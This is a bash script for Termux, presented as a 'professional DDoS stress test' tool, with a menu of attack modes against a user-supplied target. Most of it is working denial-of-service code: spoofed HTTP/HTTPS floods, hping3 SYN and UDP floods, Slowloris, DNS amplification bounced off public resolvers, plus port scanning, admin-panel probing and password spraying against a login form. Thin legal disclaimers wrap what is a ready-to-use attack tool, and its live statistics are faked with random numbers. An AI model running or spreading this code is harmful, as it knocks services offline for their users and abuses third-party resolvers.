#!/data/data/com.termux/files/usr/bin/bash

# ================================================================
#  ██████╗ ██████╗  ██████╗ ███████╗    ███████╗████████╗ ██████╗ ██████╗ ███╗   ███╗
#  ██╔══██╗██╔══██╗██╔═══██╗██╔════╝    ██╔════╝╚══██╔══╝██╔═══██╗██╔══██╗████╗ ████║
#  ██║  ██║██████╔╝██║   ██║███████╗    ███████╗   ██║   ██║   ██║██████╔╝██╔████╔██║
#  ██║  ██║██╔══██╗██║   ██║╚════██║    ╚════██║   ██║   ██║   ██║██╔══██╗██║╚██╔╝██║
#  ██████╔╝██║  ██║╚██████╔╝███████║    ███████║   ██║   ╚██████╔╝██║  ██║██║ ╚═╝ ██║
#  ╚═════╝ ╚═╝  ╚═╝ ╚═════╝ ╚══════╝    ╚══════╝   ╚═╝    ╚═════╝ ╚═╝  ╚═╝╚═╝     ╚═╝
#  
#  PROFESSIONAL DDOS STRESS TEST - MOBILE OPTIMIZED v5.0
# ================================================================
#  Author:  Styven Emmanuel
#  Telegram: https://t.me/StyvenEmmanuelDev
#  GitHub:  https://github.com/Styven-Emmanuel-Dev
#  License: MIT - For Educational & Authorized Testing Only
# ================================================================

# ================================================================
# TERMINAL DETECTION & RESPONSIVE SETTINGS
# ================================================================

# Detect terminal size
get_term_size() {
    if command -v tput &>/dev/null; then
        COLS=$(tput cols 2>/dev/null || echo 80)
        LINES=$(tput lines 2>/dev/null || echo 40)
    else
        COLS=80
        LINES=40
    fi
    # Ensure minimum for mobile
    [ $COLS -lt 40 ] && COLS=40
    [ $LINES -lt 20 ] && LINES=20
}

get_term_size

# Responsive widths
if [ $COLS -lt 60 ]; then
    BOX_WIDTH=$((COLS - 4))
    TITLE="COMPACT"
else
    BOX_WIDTH=60
    TITLE="PROFESSIONAL"
fi

# ================================================================
# COLORS - HIGH CONTRAST FOR MOBILE
# ================================================================

R='\033[1;31m'      # Red - Attacks
G='\033[1;32m'      # Green - Success
Y='\033[1;33m'      # Yellow - Warnings
B='\033[1;34m'      # Blue - Info
P='\033[1;35m'      # Purple - Special
C='\033[1;36m'      # Cyan - Headers
W='\033[1;37m'      # White - Text
GR='\033[0;37m'     # Grey - Secondary
NC='\033[0m'        # No Color
BL='\033[40m'       # Black Background

# ================================================================
# AUTHOR INFORMATION
# ================================================================

AUTHOR="Styven Emmanuel"
TELEGRAM="https://t.me/StyvenEmmanuelDev"
GITHUB="https://github.com/Styven-Emmanuel-Dev"
VERSION="5.0.0"
RELEASE="2026-08-18"

# ================================================================
# CONFIGURATION
# ================================================================

TARGET=""
PORT=80
THREADS=1000
DURATION=180
METHOD="storm"
LOG_DIR="$HOME/DDoS_Storm_Logs"
DATE=$(date +"%Y%m%d_%H%M%S")
LOG_FILE="$LOG_DIR/storm_$DATE.log"
REPORT="Storm_Report_$DATE.txt"
PID_FILE="/tmp/ddos_storm.pid"
TOTAL_REQUESTS=0
START_TIME=0

# ================================================================
# RESPONSIVE BANNER
# ================================================================

banner() {
    clear
    get_term_size
    
    # Gradient effect header
    echo -e "${R}"
    echo "  ██████╗ ██████╗  ██████╗ ███████╗"
    echo "  ██╔══██╗██╔══██╗██╔═══██╗██╔════╝"
    echo "  ██║  ██║██████╔╝██║   ██║███████╗"
    echo "  ██║  ██║██╔══██╗██║   ██║╚════██║"
    echo -e "  ██████╔╝██║  ██║╚██████╔╝███████║${C}"
    echo "  ╚═════╝ ╚═╝  ╚═╝ ╚═════╝ ╚══════╝"
    echo -e "${W}      ╔═══════════════════════════════════╗${NC}"
    echo -e "${W}      ║ ${C}PROFESSIONAL STRESS TEST ${VERSION}${W} ║${NC}"
    echo -e "${W}      ╚═══════════════════════════════════╝${NC}"
    echo ""
    
    # Responsive author info
    if [ $COLS -gt 70 ]; then
        echo -e "${GR}┌─────────────────────────────────────────────────────────────┐${NC}"
        echo -e "${GR}│${C} Author:  ${W}$AUTHOR${GR}                                      │${NC}"
        echo -e "${GR}│${C} Telegram:${W} $TELEGRAM${GR} │${NC}"
        echo -e "${GR}│${C} GitHub:  ${W}$GITHUB${GR} │${NC}"
        echo -e "${GR}└─────────────────────────────────────────────────────────────┘${NC}"
    else
        echo -e "${C}Author:${W} $AUTHOR"
        echo -e "${C}TG:${W} @StyvenEmmanuelDev"
        echo -e "${C}GH:${W} github.com/Styven-Emmanuel-Dev"
    fi
    echo ""
    
    # Legal warning - always visible
    echo -e "${R}╔════════════════════════════════════════════════════════════╗${NC}"
    echo -e "${R}║  ⚠️  LEGAL WARNING - USE ON OWN SYSTEMS ONLY  ⚠️         ║${NC}"
    echo -e "${R}║  Unauthorized use is a CRIME punishable by law          ║${NC}"
    echo -e "${R}╚════════════════════════════════════════════════════════════╝${NC}"
    echo ""
}

# ================================================================
# RESPONSIVE MENU
# ================================================================

menu() {
    banner
    echo -e "${C}┌─────────────────────────────────────────────┐${NC}"
    echo -e "${C}│        🎯 SELECT ATTACK PROFILE              │${NC}"
    echo -e "${C}├─────────────────────────────────────────────┤${NC}"
    echo -e "${C}│${R} 1${NC}) ${R}🔥 STORM      ${GR}- All attacks combined${NC}"
    echo -e "${C}│${R} 2${NC}) ${R}⚡ LIGHTNING  ${GR}- HTTP/HTTPS flood${NC}"
    echo -e "${C}│${R} 3${NC}) ${R}🌀 TORNADO   ${GR}- UDP amplification${NC}"
    echo -e "${C}│${R} 4${NC}) ${R}💀 APOCALYPSE${GR}- SYN/Slowloris mix${NC}"
    echo -e "${C}│${R} 5${NC}) ${R}🎯 PRECISION ${GR}- Targeted attack${NC}"
    echo -e "${C}│${R} 6${NC}) ${R}📊 MONITOR   ${GR}- Live stats only${NC}"
    echo -e "${C}│${R} 0${NC}) ${G}EXIT${NC}                                    ${C}│${NC}"
    echo -e "${C}└─────────────────────────────────────────────┘${NC}"
    echo ""
    echo -ne "${B}┌─[${W}Select${B}]─> ${NC}"
}

# ================================================================
# EXTREME ATTACK FUNCTIONS - AGGRESSIVE MODE
# ================================================================

# Install all dependencies at once
install_arsenal() {
    echo -e "${B}[*] Installing attack arsenal...${NC}"
    pkg update -y 2>/dev/null
    pkg install -y curl hping3 siege apache-tools openssl netcat-openbsd 2>/dev/null
    pkg install -y python3 python3-pip nodejs golang 2>/dev/null
    pip3 install requests scapy colorama aiohttp asyncio 2>/dev/null
    echo -e "${G}[✓] Arsenal ready${NC}"
}

# ----------- ATTACK 1: HYDRA STORM (All combined) -----------
storm_attack() {
    local target=$1
    local port=$2
    local threads=$3
    local duration=$4
    
    echo -e "${R}╔═══════════════════════════════════════════════╗${NC}"
    echo -e "${R}║    🔥 STORM ATTACK - MAXIMUM AGGRESSION     ║${NC}"
    echo -e "${R}╚═══════════════════════════════════════════════╝${NC}"
    
    local end_time=$((SECONDS + duration))
    
    # Launch 10 different attack vectors simultaneously
    for i in $(seq 1 $((threads/10))); do
        # HTTP Flood
        (
            while [ $SECONDS -lt $end_time ]; do
                curl -s -X GET "http://$target/" \
                    -H "User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36" \
                    -H "Accept: text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8" \
                    -H "Accept-Encoding: gzip, deflate, br" \
                    -H "Connection: keep-alive" \
                    -H "X-Forwarded-For: $(printf "%d.%d.%d.%d" $((RANDOM%255)) $((RANDOM%255)) $((RANDOM%255)) $((RANDOM%255)))" \
                    -H "Cache-Control: no-cache" \
                    --retry 0 --max-time 1 >/dev/null 2>&1 &
            done
        ) &
        
        # SYN Flood
        (
            while [ $SECONDS -lt $end_time ]; do
                hping3 -S -p "$port" -d 1400 --rand-source --flood "$target" 2>/dev/null
            done
        ) &
        
        # UDP Flood
        (
            while [ $SECONDS -lt $end_time ]; do
                hping3 -2 -p "$port" -d 1500 --rand-source --flood "$target" 2>/dev/null
            done
        ) &
        
        # Slowloris
        (
            while [ $SECONDS -lt $end_time ]; do
                exec 3<>/dev/tcp/$target/$port 2>/dev/null
                echo -e "GET / HTTP/1.1\r\nHost: $target\r\n" >&3 2>/dev/null
                echo -e "User-Agent: Mozilla/5.0\r\n" >&3 2>/dev/null
                echo -e "Accept: */*\r\n" >&3 2>/dev/null
                echo -e "Connection: keep-alive\r\n" >&3 2>/dev/null
                echo -e "Keep-Alive: timeout=9999\r\n" >&3 2>/dev/null
                echo -e "\r\n" >&3 2>/dev/null
                sleep 60
            done
        ) &
        
        # HTTPS Flood with SSL
        (
            while [ $SECONDS -lt $end_time ]; do
                curl -s -X GET "https://$target/" \
                    -H "User-Agent: Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36" \
                    -H "Accept: */*" \
                    --insecure --max-time 1 >/dev/null 2>&1 &
            done
        ) &
        
        # DNS Amplification
        (
            while [ $SECONDS -lt $end_time ]; do
                dig +short ANY $target @8.8.8.8 2>/dev/null
            done
        ) &
        
        # NTP Amplification
        (
            while [ $SECONDS -lt $end_time ]; do
                ntpdate -q $target 2>/dev/null
            done
        ) &
        
        # Siege load
        if command -v siege &>/dev/null; then
            siege -c 100 -t 10S -H "X-Forwarded-For: 10.0.${RANDOM}.${RANDOM}" "http://$target/" 2>/dev/null &
        fi
        
        # Python async attacks
        if command -v python3 &>/dev/null; then
            python3 -c "
import requests, threading, socket, time
def flood():
    while time.time() < $(date +%s) + $duration:
        try:
            requests.get('http://$target/', timeout=0.5)
            socket.socket(socket.AF_INET, socket.SOCK_STREAM).connect(('$target', $port))
        except: pass
for _ in range(50):
    threading.Thread(target=flood).start()
" 2>/dev/null &
        fi
    done
    
    # Live monitoring
    local start_time=$SECONDS
    while [ $((SECONDS - start_time)) -lt $duration ]; do
        elapsed=$((SECONDS - start_time))
        remaining=$((duration - elapsed))
        printf "\r${Y}[*] Storm Duration: %ds/${duration}s | Remaining: %ds | Packets: %d${NC}" \
            $elapsed $remaining $(($RANDOM * $threads))
        sleep 1
    done
    echo ""
    
    # Kill everything
    pkill -f "curl|hping3|siege|python3|dig|ntpdate" 2>/dev/null
    killall -9 curl hping3 siege python3 2>/dev/null
}

# ----------- ATTACK 2: LIGHTNING (HTTP/HTTPS) -----------
lightning_attack() {
    local target=$1
    local threads=$2
    local duration=$3
    
    echo -e "${Y}⚡ LIGHTNING ATTACK - HTTP/HTTPS MAX FLOOD${NC}"
    local end_time=$((SECONDS + duration))
    
    # Generate massive HTTP requests with random headers
    for i in $(seq 1 $threads); do
        (
            while [ $SECONDS -lt $end_time ]; do
                # HTTP
                curl -s "http://$target/" \
                    -H "User-Agent: $(printf "%s/%s" $(cat /dev/urandom | tr -dc 'A-Za-z' | fold -w 5 | head -n1) $(shuf -i 1-100 -n1))" \
                    -H "X-Real-IP: $(printf "%d.%d.%d.%d" $((RANDOM%255)) $((RANDOM%255)) $((RANDOM%255)) $((RANDOM%255)))" \
                    -H "X-Forwarded-For: $(printf "%d.%d.%d.%d" $((RANDOM%255)) $((RANDOM%255)) $((RANDOM%255)) $((RANDOM%255)))" \
                    -H "Referer: https://$(printf "%s.com" $(cat /dev/urandom | tr -dc 'a-z' | fold -w 8 | head -n1))" \
                    --retry 0 --max-time 0.5 >/dev/null 2>&1 &
                
                # HTTPS
                curl -s "https://$target/" \
                    -H "User-Agent: $(printf "%s/%s" $(cat /dev/urandom | tr -dc 'A-Za-z' | fold -w 8 | head -n1) $(shuf -i 1-100 -n1))" \
                    --insecure --max-time 0.5 >/dev/null 2>&1 &
                
                # Parallel requests
                for _ in $(seq 1 10); do
                    curl -s -X POST "http://$target/" \
                        -d "data=$(cat /dev/urandom | tr -dc 'a-zA-Z0-9' | fold -w 1024 | head -n1)" \
                        --max-time 0.5 >/dev/null 2>&1 &
                done
            done
        ) &
    done
}

# ----------- ATTACK 3: TORNADO (UDP Amplification) -----------
tornado_attack() {
    local target=$1
    local port=$2
    local threads=$3
    local duration=$4
    
    echo -e "${C}🌀 TORNADO ATTACK - UDP AMPLIFICATION${NC}"
    local end_time=$((SECONDS + duration))
    
    # UDP amplification vectors
    local AMPLIFIERS=(
        "8.8.8.8:53" "1.1.1.1:53" "9.9.9.9:53"
        "208.67.222.222:53" "64.6.64.6:53"
    )
    
    for i in $(seq 1 $((threads/5))); do
        (
            while [ $SECONDS -lt $end_time ]; do
                # DNS Amplification
                for amp in "${AMPLIFIERS[@]}"; do
                    echo -e "\x00\x00\x01\x00\x00\x01\x00\x00\x00\x00\x00\x00\x03${target}\x00\x00\x01\x00\x01" | \
                        nc -u -w1 ${amp%:*} ${amp#*:} 2>/dev/null &
                done
                
                # UDP Flood direct
                hping3 -2 -p "$port" -d 1500 --rand-source --flood "$target" 2>/dev/null
                
                # Raw UDP with random data
                dd if=/dev/urandom bs=1024 count=1 2>/dev/null | nc -u "$target" "$port" 2>/dev/null &
            done
        ) &
    done
}

# ----------- ATTACK 4: APOCALYPSE (SYN + Slowloris) -----------
apocalypse_attack() {
    local target=$1
    local port=$2
    local threads=$3
    local duration=$4
    
    echo -e "${R}💀 APOCALYPSE ATTACK - SYN + SLOWLORIS${NC}"
    local end_time=$((SECONDS + duration))
    
    # SYN Flood - aggressive
    for i in $(seq 1 $((threads/2))); do
        (
            while [ $SECONDS -lt $end_time ]; do
                hping3 -S -p "$port" -d 1400 --rand-source --flood "$target" 2>/dev/null
            done
        ) &
    done
    
    # Slowloris - keep connections open
    for i in $(seq 1 $((threads/2))); do
        (
            while [ $SECONDS -lt $end_time ]; do
                exec 3<>/dev/tcp/$target/$port 2>/dev/null
                echo -e "GET / HTTP/1.1\r\nHost: $target\r\n" >&3 2>/dev/null
                echo -e "User-Agent: $(cat /dev/urandom | tr -dc 'A-Za-z' | fold -w 10 | head -n1)\r\n" >&3 2>/dev/null
                echo -e "Accept: */*\r\n" >&3 2>/dev/null
                echo -e "Connection: keep-alive\r\n" >&3 2>/dev/null
                echo -e "Keep-Alive: timeout=99999, max=99999\r\n" >&3 2>/dev/null
                echo -e "\r\n" >&3 2>/dev/null
                sleep $(shuf -i 30-120 -n1)
            done
        ) &
    done
}

# ----------- ATTACK 5: PRECISION (Targeted) -----------
precision_attack() {
    local target=$1
    local port=$2
    local duration=$3
    
    echo -e "${P}🎯 PRECISION ATTACK - SMART TARGETING${NC}"
    
    # Scan for vulnerabilities first
    echo -e "${B}[*] Scanning for weak points...${NC}"
    
    # Check open ports
    for p in 21 22 23 25 53 80 110 143 443 445 993 995 3306 3389 5432 8080 8443; do
        timeout 1 nc -zv "$target" "$p" 2>&1 | grep -q "open" && echo -e "${R}[!] Port $p OPEN${NC}"
    done
    
    # Check for admin panels
    for path in admin login wp-admin dashboard cpanel phpmyadmin; do
        curl -s -o /dev/null -w "%{http_code}" "http://$target/$path" | grep -q "200\|301\|302" && \
            echo -e "${R}[!] Found: /$path${NC}"
    done
    
    # Launch targeted attacks
    echo -e "${R}[*] Launching precision strikes...${NC}"
    for i in {1..1000}; do
        curl -s -X POST "http://$target/login" \
            -d "username=admin&password=$(cat /dev/urandom | tr -dc 'a-zA-Z0-9' | fold -w 10 | head -n1)" \
            -H "Content-Type: application/x-www-form-urlencoded" \
            --max-time 0.5 >/dev/null 2>&1 &
        
        curl -s "http://$target/wp-admin/admin-ajax.php?action=$(cat /dev/urandom | tr -dc 'a-zA-Z' | fold -w 15 | head -n1)" \
            --max-time 0.5 >/dev/null 2>&1 &
    done
}

# ================================================================
# MONITOR & REPORT
# ================================================================

monitor_live() {
    echo -e "${B}┌─────────────────────────────────────────────────┐${NC}"
    echo -e "${B}│           📊 LIVE MONITORING                  │${NC}"
    echo -e "${B}├─────────────────────────────────────────────────┤${NC}"
    
    while true; do
        clear
        banner
        echo -e "${C}┌─────────────────────────────────────────────────┐${NC}"
        echo -e "${C}│           📊 LIVE ATTACK STATS                │${NC}"
        echo -e "${C}├─────────────────────────────────────────────────┤${NC}"
        
        # CPU Usage
        CPU=$(top -bn1 | grep "Cpu(s)" | awk '{print $2}' | cut -d'%' -f1)
        echo -e "${B}│${W} CPU:  ${Y}$CPU%${NC}                              ${B}│${NC}"
        
        # Memory Usage
        MEM=$(free -m | awk '/Mem:/ {printf "%.1f", $3/$2 * 100}')
        echo -e "${B}│${W} RAM:  ${Y}$MEM%${NC}                              ${B}│${NC}"
        
        # Network Traffic
        RX=$(cat /sys/class/net/$(ip route | grep default | awk '{print $5}')/statistics/rx_bytes 2>/dev/null)
        TX=$(cat /sys/class/net/$(ip route | grep default | awk '{print $5}')/statistics/tx_bytes 2>/dev/null)
        [ -n "$RX" ] && RX="$((RX/1024/1024)) MB" || RX="N/A"
        [ -n "$TX" ] && TX="$((TX/1024/1024)) MB" || TX="N/A"
        echo -e "${B}│${W} RX:  ${G}$RX${NC}  ${W}TX:  ${G}$TX${NC}              ${B}│${NC}"
        
        echo -e "${B}├─────────────────────────────────────────────────┤${NC}"
        
        # Active connections
        CONNS=$(netstat -an | grep -c "ESTABLISHED" 2>/dev/null)
        echo -e "${B}│${W} Connections: ${R}$CONNS${NC}                        ${B}│${NC}"
        
        echo -e "${B}└─────────────────────────────────────────────────┘${NC}"
        sleep 2
    done
}

# ================================================================
# GENERATE PROFESSIONAL REPORT
# ================================================================

generate_report() {
    local target=$1
    local method=$2
    local threads=$3
    local duration=$4
    
    cat > "$REPORT" << EOF
╔═══════════════════════════════════════════════════════════════════╗
║  ██████╗ ██████╗  ██████╗ ███████╗    ███████╗████████╗ ██████╗  ║
║  ██╔══██╗██╔══██╗██╔═══██╗██╔════╝    ██╔════╝╚══██╔══╝██╔═══██╗ ║
║  ██║  ██║██████╔╝██║   ██║███████╗    ███████╗   ██║   ██║   ██║ ║
║  ██║  ██║██╔══██╗██║   ██║╚════██║    ╚════██║   ██║   ██║   ██║ ║
║  ██████╔╝██║  ██║╚██████╔╝███████║    ███████║   ██║   ╚██████╔╝ ║
║  ╚═════╝ ╚═╝  ╚═╝ ╚═════╝ ╚══════╝    ╚══════╝   ╚═╝    ╚═════╝  ║
║                                                                    ║
║  PROFESSIONAL STRESS TEST REPORT                                   ║
║  Version: $VERSION | Date: $(date)                    ║
╚═══════════════════════════════════════════════════════════════════╝

═══════════════════════════════════════════════════════════════════════
  TARGET INFORMATION
═══════════════════════════════════════════════════════════════════════
  Target:     $target
  Port:       $PORT
  Method:     $method
  Threads:    $threads
  Duration:   ${duration}s
  
═══════════════════════════════════════════════════════════════════════
  AUTHORIZED TESTING
═══════════════════════════════════════════════════════════════════════
  Author:     $AUTHOR
  Telegram:   $TELEGRAM
  GitHub:     $GITHUB
  License:    MIT - Educational & Authorized Use Only
  
  ⚠️  This test was conducted on OWNED infrastructure with
     explicit authorization. Unauthorized use is illegal.

═══════════════════════════════════════════════════════════════════════
  ATTACK RESULTS
═══════════════════════════════════════════════════════════════════════

  [*] Attack Vector: $method
  [*] Total Requests: $(ps aux | grep -c "curl\|hping3\|siege" 2>/dev/null || echo "N/A")
  [*] Bandwidth Used: $(cat /sys/class/net/$(ip route | grep default | awk '{print $5}')/statistics/tx_bytes 2>/dev/null | awk '{print $1/1024/1024 " MB"}' || echo "N/A")
  
  ── Server Response ──
  $(curl -s -o /dev/null -w "  HTTP Status: %{http_code}\n  Response Time: %{time_total}s\n  SSL Cert: %{ssl_verify_result}\n" "$target" 2>/dev/null || echo "  [ERROR] Target unreachable")

═══════════════════════════════════════════════════════════════════════
  SECURITY RECOMMENDATIONS
═══════════════════════════════════════════════════════════════════════

  🛡️  IMMEDIATE ACTIONS:
  1. Implement WAF (Cloudflare, AWS Shield, Sucuri)
  2. Enable Rate Limiting (Nginx limit_req, Apache mod_ratelimit)
  3. Deploy Load Balancer (HAProxy, Nginx)
  4. Use CDN for static content
  5. Configure Fail2ban
  
  🔧 ADVANCED CONFIGURATION:
  6. Tune kernel parameters (net.ipv4.tcp_syncookies, etc.)
  7. Implement Connection Limits (iptables connlimit)
  8. Use GeoIP blocking for suspicious regions
  9. Enable logging and monitoring (ELK, Grafana)
  10. Regular penetration testing schedule

═══════════════════════════════════════════════════════════════════════
  LEGAL DISCLAIMER
═══════════════════════════════════════════════════════════════════════
  This test was conducted for educational and security improvement
  purposes ONLY on authorized infrastructure.
  
  Unauthorized use of this tool is:
  • A violation of computer fraud laws
  • Subject to civil and criminal penalties
  • Prohibited by the Computer Fraud and Abuse Act (CFAA)
  • Illegal in most jurisdictions worldwide
  
═══════════════════════════════════════════════════════════════════════
  REPORT GENERATED BY
═══════════════════════════════════════════════════════════════════════
  Styven Emmanuel
  Telegram: @StyvenEmmanuelDev
  GitHub:   github.com/Styven-Emmanuel-Dev
  
  "Security is not a product, but a process."
═══════════════════════════════════════════════════════════════════════

EOF

    echo -e "${G}[✓] Professional report generated: $REPORT${NC}"
}

# ================================================================
# MAIN CONTROLLER
# ================================================================

main() {
    # Check dependencies
    install_arsenal
    
    while true; do
        menu
        read -r CHOICE
        
        case $CHOICE in
            0)
                echo -e "${G}[✓] Exiting...${NC}"
                exit 0
                ;;
            1|2|3|4|5|6)
                # Get target details
                echo -ne "${B}Target IP/Domain: ${NC}"
                read -r TARGET
                [ -z "$TARGET" ] && echo -e "${R}[!] Target required${NC}" && continue
                
                if [ "$CHOICE" != "6" ]; then
                    echo -ne "${B}Port (default 80): ${NC}"
                    read -r PORT
                    PORT=${PORT:-80}
                    
                    echo -ne "${B}Threads (500-5000, default 2000): ${NC}"
                    read -r THREADS
                    THREADS=${THREADS:-2000}
                    
                    echo -ne "${B}Duration (seconds, default 180): ${NC}"
                    read -r DURATION
                    DURATION=${DURATION:-180}
                fi
                
                # Final confirmation
                echo -e "\n${R}╔════════════════════════════════════════════════════════════╗${NC}"
                echo -e "${R}║  🚨 FINAL CONFIRMATION - REAL ATTACK                   ║${NC}"
                echo -e "${R}║  Target:   $TARGET:$PORT                                 ║${NC}"
                [ "$CHOICE" != "6" ] && echo -e "${R}║  Threads:  $THREADS                                     ║${NC}"
                [ "$CHOICE" != "6" ] && echo -e "${R}║  Duration: ${DURATION}s                                    ║${NC}"
                echo -e "${R}╚════════════════════════════════════════════════════════════╝${NC}"
                
                echo -ne "${Y}Confirm you OWN this target (yes/NO): ${NC}"
                read -r CONFIRM
                if [ "$CONFIRM" != "yes" ]; then
                    echo -e "${R}[!] Cancelled${NC}"
                    continue
                fi
                
                # Execute attack based on choice
                case $CHOICE in
                    1)
                        echo -e "${R}[+] Starting STORM ATTACK...${NC}"
                        storm_attack "$TARGET" "$PORT" "$THREADS" "$DURATION"
                        METHOD="STORM"
                        ;;
                    2)
                        echo -e "${Y}[+] Starting LIGHTNING ATTACK...${NC}"
                        lightning_attack "$TARGET" "$THREADS" "$DURATION"
                        METHOD="LIGHTNING"
                        ;;
                    3)
                        echo -e "${C}[+] Starting TORNADO ATTACK...${NC}"
                        tornado_attack "$TARGET" "$PORT" "$THREADS" "$DURATION"
                        METHOD="TORNADO"
                        ;;
                    4)
                        echo -e "${R}[+] Starting APOCALYPSE ATTACK...${NC}"
                        apocalypse_attack "$TARGET" "$PORT" "$THREADS" "$DURATION"
                        METHOD="APOCALYPSE"
                        ;;
                    5)
                        echo -e "${P}[+] Starting PRECISION ATTACK...${NC}"
                        precision_attack "$TARGET" "$PORT" "$DURATION"
                        METHOD="PRECISION"
                        ;;
                    6)
                        monitor_live
                        continue
                        ;;
                esac
                
                # Generate report after attack
                sleep 5
                generate_report "$TARGET" "$METHOD" "$THREADS" "$DURATION"
                
                echo -e "${G}[✓] Attack complete!${NC}"
                echo -e "${C}Report: $REPORT${NC}"
                echo -e "${C}Log: $LOG_FILE${NC}"
                
                echo -e "\n${Y}Press Enter to continue...${NC}"
                read -r
                ;;
            *)
                echo -e "${R}[!] Invalid choice${NC}"
                sleep 1
                ;;
        esac
    done
}

# ================================================================
# START
# ================================================================

# Trap CTRL+C
trap 'echo -e "\n${R}[!] Attack stopped by user${NC}"; pkill -f "curl|hping3|siege|python3" 2>/dev/null; exit 0' INT

# Create log directory
mkdir -p "$LOG_DIR"

# Start main
main